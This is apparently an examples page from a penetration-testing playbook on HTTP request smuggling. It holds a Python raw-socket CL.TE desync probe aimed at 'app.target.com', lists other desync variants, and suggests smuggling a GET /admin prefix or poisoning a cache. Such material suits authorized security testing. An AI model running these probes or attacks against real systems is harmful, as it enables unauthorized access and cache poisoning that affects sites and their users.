# request-smuggling — Examples

Target front-end: Cloudflare → nginx origin, `app.target.com` in scope.

```bash
D=target.com
# CL.TE time-delay detection probe (raw socket, python):
python3 - <<'EOF'
import socket
s = socket.create_connection(("app.target.com", 443), timeout=30)  # via TLS in practice
req = (
 "POST / HTTP/1.1\r\nHost: app.target.com\r\n"
 "Content-Type: application/x-www-form-urlencoded\r\n"
 "Content-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n"
 "0\r\n\r\n"
 "GET /delay10 HTTP/1.1\r\nHost: app.target.com\r\n\r\n"
)
# send probe, then a normal GET; if the normal GET is delayed ~10s -> CL.TE desync
EOF
# TE.CL, TE.TE obfuscation, H2.CL via Burp/h2, 0.CL with Expect: 100-continue — same pattern
```

Weaponize minimally: smuggle `GET /admin HTTP/1.1` prefix and observe your own next response (queue poisoning) or poison the cache for a marker path → handoff to `cache-attacks`. Log leads to `request-smuggling-leads.json` + `notes/`.
